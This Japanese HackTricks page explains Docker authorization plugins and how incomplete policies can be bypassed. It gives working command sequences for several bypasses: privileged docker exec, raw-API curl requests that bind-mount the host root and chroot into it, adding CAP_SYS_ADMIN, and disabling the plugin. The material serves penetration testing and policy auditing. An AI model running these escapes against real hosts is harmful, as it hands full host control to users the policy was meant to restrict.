# <span class="translation-source-anchor" id="runtime-authorization-plugins"></span>ランタイム認可プラグイン

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概要

ランタイム認可プラグインは、呼び出し元が特定のデーモン操作を実行できるかどうかを判断する追加のポリシーレイヤーです。Dockerはその典型例です。デフォルトでは、Dockerデーモンと通信できる人は誰でも、実質的にデーモンを広範に制御できます。認可プラグインは、認証済みユーザーと要求されたAPI操作を調べ、ポリシーに従ってリクエストを許可または拒否することで、このモデルを制限しようとします。

攻撃者がすでにDocker API、または`docker`グループのユーザーにアクセスできる場合、悪用のモデルが変わるため、このトピックには独立したページを設ける価値があります。こうした環境では、もはや問題は「デーモンに到達できるか」だけではなく、「デーモンは認可レイヤーによって制限されているのか。制限されているなら、未処理のエンドポイント、脆弱なJSON解析、あるいはプラグイン管理権限を通じて、そのレイヤーを回避できるか」になります。

## <span class="translation-source-anchor" id="operation"></span>動作

リクエストがDockerデーモンに到達すると、認可サブシステムはリクエストのコンテキストを、インストール済みの1つ以上のプラグインに渡すことができます。プラグインからは、認証済みユーザーのID、リクエストの詳細、選択されたヘッダー、およびコンテンツタイプが適切な場合はリクエストまたはレスポンス本文の一部を確認できます。複数のプラグインを連結でき、すべてのプラグインがリクエストを許可した場合にのみアクセスが認められます。

このモデルは強固に見えますが、安全性はポリシー作成者がAPIをどれだけ完全に理解しているかに全面的に左右されます。`docker run --privileged`をブロックしても`docker exec`を見落としたり、トップレベルの`Binds`などの別のJSONキーを見逃したり、プラグイン管理を許可したりするプラグインでは、制限されているという誤った安心感を与えながら、直接的な権限昇格経路を残してしまう可能性があります。

## <span class="translation-source-anchor" id="よくある-plugin-の調査対象"></span><span class="translation-source-anchor" id="common-plugin-targets"></span>一般的なプラグインの対象

ポリシーのレビューで重要となる領域は次のとおりです。

- コンテナ作成エンドポイント
- `HostConfig`フィールド。`Binds`、`Mounts`、`Privileged`、`CapAdd`、`PidMode`、および名前空間共有オプションなど
- `docker exec`の動作
- プラグイン管理エンドポイント
- 意図されたポリシーモデルの範囲外で、ランタイム操作を間接的に引き起こせるあらゆるエンドポイント

かつては、Twistlockの`authz`プラグインや`authobot`のような学習用のシンプルなプラグインが、このモデルの学習に役立ちました。ポリシーファイルやコードパスから、エンドポイントと操作の対応付けが実際にどう実装されているかが分かったためです。評価作業で重要なのは、最も目立つCLIコマンドだけでなく、APIの全体像をポリシー作成者が理解していなければならないという点です。

## <span class="translation-source-anchor" id="abuse"></span>悪用

まず、実際に何がブロックされているかを把握します。デーモンが操作を拒否すると、エラーにプラグイン名が含まれることが多く、使用中の制御を特定する手がかりになります。

```bash
docker ps
docker run --rm -it --privileged ubuntu:24.04 bash
docker plugin ls
```

より広範なエンドポイントのプロファイリングが必要な場合は、`docker_auth_profiler`などのツールが役立ちます。プラグインで実際に許可されているAPIルートやJSON構造を確認するという、通常は繰り返しがちな作業を自動化できるためです。

環境でカスタムプラグインが使われていて、APIを操作できる場合は、実際にフィルタリングされているオブジェクトフィールドを列挙します。

```bash
docker version
docker inspect <container> 2>/dev/null | head
curl --unix-socket /var/run/docker.sock http:/version
curl --unix-socket /var/run/docker.sock http:/v1.41/containers/json
```

多くの認可の不備は、概念単位ではなくフィールド単位で発生するため、これらの確認は重要です。プラグインはCLIのパターンを拒否しても、同等のAPI構造を完全にはブロックしない場合があります。

### <span class="translation-source-anchor" id="完全な例-docker-exec-によりコンテナ作成後に権限が追加される"></span><span class="translation-source-anchor" id="full-example-docker-exec-adds-privilege-after-container-creation"></span>完全な例：コンテナ作成後に`docker exec`で権限を追加する

特権コンテナの作成をブロックしていても、制限なしのコンテナ作成と`docker exec`を許可するポリシーは、依然として回避される可能性があります。

```bash
docker run -d --security-opt seccomp=unconfined --security-opt apparmor=unconfined ubuntu:24.04 sleep infinity
docker ps
docker exec -it --privileged <container_id> bash
```

デーモンが2番目の手順を受け入れると、ポリシー作成者が制限されていると考えていたコンテナ内で、ユーザーは特権を持つ対話型プロセスを再び実行できるようになります。

呼び出し元がDockerソケットに直接アクセスできない場合でも、制限付きの`sudo`ルールによって同じ経路が生じることがあります。たとえば、root権限で実行できる`/usr/bin/docker exec *`の許可があると、呼び出し元がDockerの`--privileged`および`--user root`オプションを指定できる場合があります。実行中のコンテナは依然として必要です。Linuxホストによっては、`docker ps`が拒否されても、`containerd-shim`プロセスのコマンドラインにコンテナIDが表示されます。このルールは調査の手掛かりとして扱い、実効的なsudoポリシー、デーモンの認可制御、ユーザー名前空間、さらに生成されたプロセスがホストデバイスや書き込み可能なホストマウントにアクセスできるかを確認してください。Dockerは、[CLIリファレンス](https://docs.docker.com/reference/cli/docker/container/exec/)でexecのオプションを説明しています。

呼び出し元が選んだComposeファイルを受け付けるroot実行のラッパーでは、`privileged: true`を拒否し、バインドマウントに`:ro`を必須にするだけでなく、[Composeのサービスモデル全体](https://docs.docker.com/reference/compose-file/services/)を検証する必要があります。`cap_add`、`security_opt`、デバイス、名前空間、ビルド入力、そしてサポートされているすべてのボリューム構文を確認してください。読み取り専用のバインドマウントでも、デーモンとカーネルのポリシーによっては、適切なケーパビリティと緩和されたセキュリティ制約を持つコンテナ内から書き込み可能になることがあります。ホストパスのプレフィックスだけに基づく許可リストや、最終パス要素に対するシンボリックリンクのチェックも確認が必要です。sudoルールと文字どおりの`docker-compose up`呼び出しは候補を特定するものです。悪用可能かどうかは、ラッパーの実効的な検証と実行時のデーモン制限によって決まります。

### <span class="translation-source-anchor" id="全文例raw-api経由のbind-mount"></span><span class="translation-source-anchor" id="full-example-bind-mount-through-raw-api"></span>完全な例：生のAPI経由でのバインドマウント

壊れたポリシーの中には、JSONの一つの形式しか検査しないものがあります。ルートファイルシステムのバインドマウントが一貫してブロックされていなければ、ホストをマウントできてしまいます。

```bash
docker version
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"ubuntu:24.04","Binds":["/:/host"]}' \
  http:/v1.41/containers/create
docker start <container_id>
docker exec -it <container_id> chroot /host /bin/bash
```

同じ考え方は`HostConfig`内に現れることもあります。

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"ubuntu:24.04","HostConfig":{"Binds":["/:/host"]}}' \
  http:/v1.41/containers/create
```

その結果、ホストのファイルシステム全体から脱出できてしまいます。興味深い点は、この回避がカーネルのバグではなく、ポリシーの適用範囲が不完全なことに起因する点です。

### <span class="translation-source-anchor" id="完全な例-未チェックの-capability-属性"></span><span class="translation-source-anchor" id="full-example-unchecked-capability-attribute"></span>完全な例：未チェックのケーパビリティ属性

ポリシーがケーパビリティ関連の属性のフィルタリングを忘れていると、攻撃者は危険なケーパビリティを取り戻すコンテナを作成できる可能性があります。

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"ubuntu:24.04","HostConfig":{"CapAdd":["SYS_ADMIN"]}}' \
  http:/v1.41/containers/create
docker start <container_id>
docker exec -it <container_id> bash
capsh --print
```

`CAP_SYS_ADMIN`または同等に強力なケーパビリティが存在すると、[capabilities.md](protections/capabilities.md)および[privileged-containers.md](privileged-containers.md)で説明されている多くの脱出手法が実行可能になります。

### <span class="translation-source-anchor" id="完全な例-plugin-を無効化する"></span><span class="translation-source-anchor" id="full-example-disabling-the-plugin"></span>完全な例：プラグインの無効化

プラグイン管理操作が許可されている場合、最も簡単な回避策は制御機能を完全に無効化することです。

```bash
docker plugin ls
docker plugin disable <plugin_name>
docker run --rm -it --privileged -v /:/host ubuntu:24.04 chroot /host /bin/bash
docker plugin enable <plugin_name>
```

これは制御プレーンレベルでのポリシーの不備です。認可レイヤーは存在しますが、本来制限されるはずのユーザーが、それを無効化する権限を依然として持っています。

## <span class="translation-source-anchor" id="確認"></span><span class="translation-source-anchor" id="checks"></span>確認項目

これらのコマンドは、ポリシーレイヤーが存在するか、またそれが完全なものか、あるいは表面的なものにすぎないかを特定することを目的としています。

```bash
docker plugin ls
docker info 2>/dev/null | grep -i authorization
docker run --rm -it --privileged ubuntu:24.04 bash
curl --unix-socket /var/run/docker.sock http:/v1.41/plugins 2>/dev/null
```

注目すべき点：

- プラグイン名を含む拒否メッセージは、認可レイヤーの存在を裏付け、多くの場合、具体的な実装も明らかにします。
- 攻撃者から見えるプラグイン一覧があれば、無効化や再設定の操作が可能かどうかを見極めるのに十分な場合があります。
- 明らかなCLI操作だけをブロックし、生のAPIリクエストをブロックしないポリシーは、そうでないと証明されるまでは回避可能と見なすべきです。

## <span class="translation-source-anchor" id="runtime-のデフォルト設定"></span><span class="translation-source-anchor" id="runtime-defaults"></span>実行時のデフォルト設定

| ランタイム／プラットフォーム | デフォルトの状態 | デフォルトの動作 | よくある手動での弱体化 |
| --- | --- | --- | --- |
| Docker Engine | デフォルトでは有効になっていない | 認可プラグインが設定されていない限り、デーモンへのアクセス権は実質的に全か無かです | 不完全なプラグインポリシー、許可リストではなく拒否リストを使う、プラグイン管理を許可する、フィールド単位の見落とし |
| Podman | 直接対応する一般的な機能はない | Podmanでは通常、Docker形式の認可プラグインよりも、Unix権限、rootless実行、API公開の判断に依存します | root権限で動作するPodman APIを広く公開する、ソケット権限が弱い |
| containerd／CRI-O | 制御モデルが異なる | これらのランタイムでは通常、Docker認可プラグインではなく、ソケット権限、ノードの信頼境界、上位レイヤーのオーケストレーター制御に依存します | ソケットをワークロードにマウントすること、ノードローカルの信頼性に関する前提が弱いこと |
| Kubernetes | Docker の認可プラグインではなく、API サーバーと kubelet の各レイヤーで認証・認可を行う | クラスター RBAC とアドミッション制御が主なポリシーレイヤー | 過度に広範な RBAC、弱いアドミッションポリシー、kubelet またはランタイム API の直接公開 |

{{#include ../../../banners/hacktricks-training.md}}
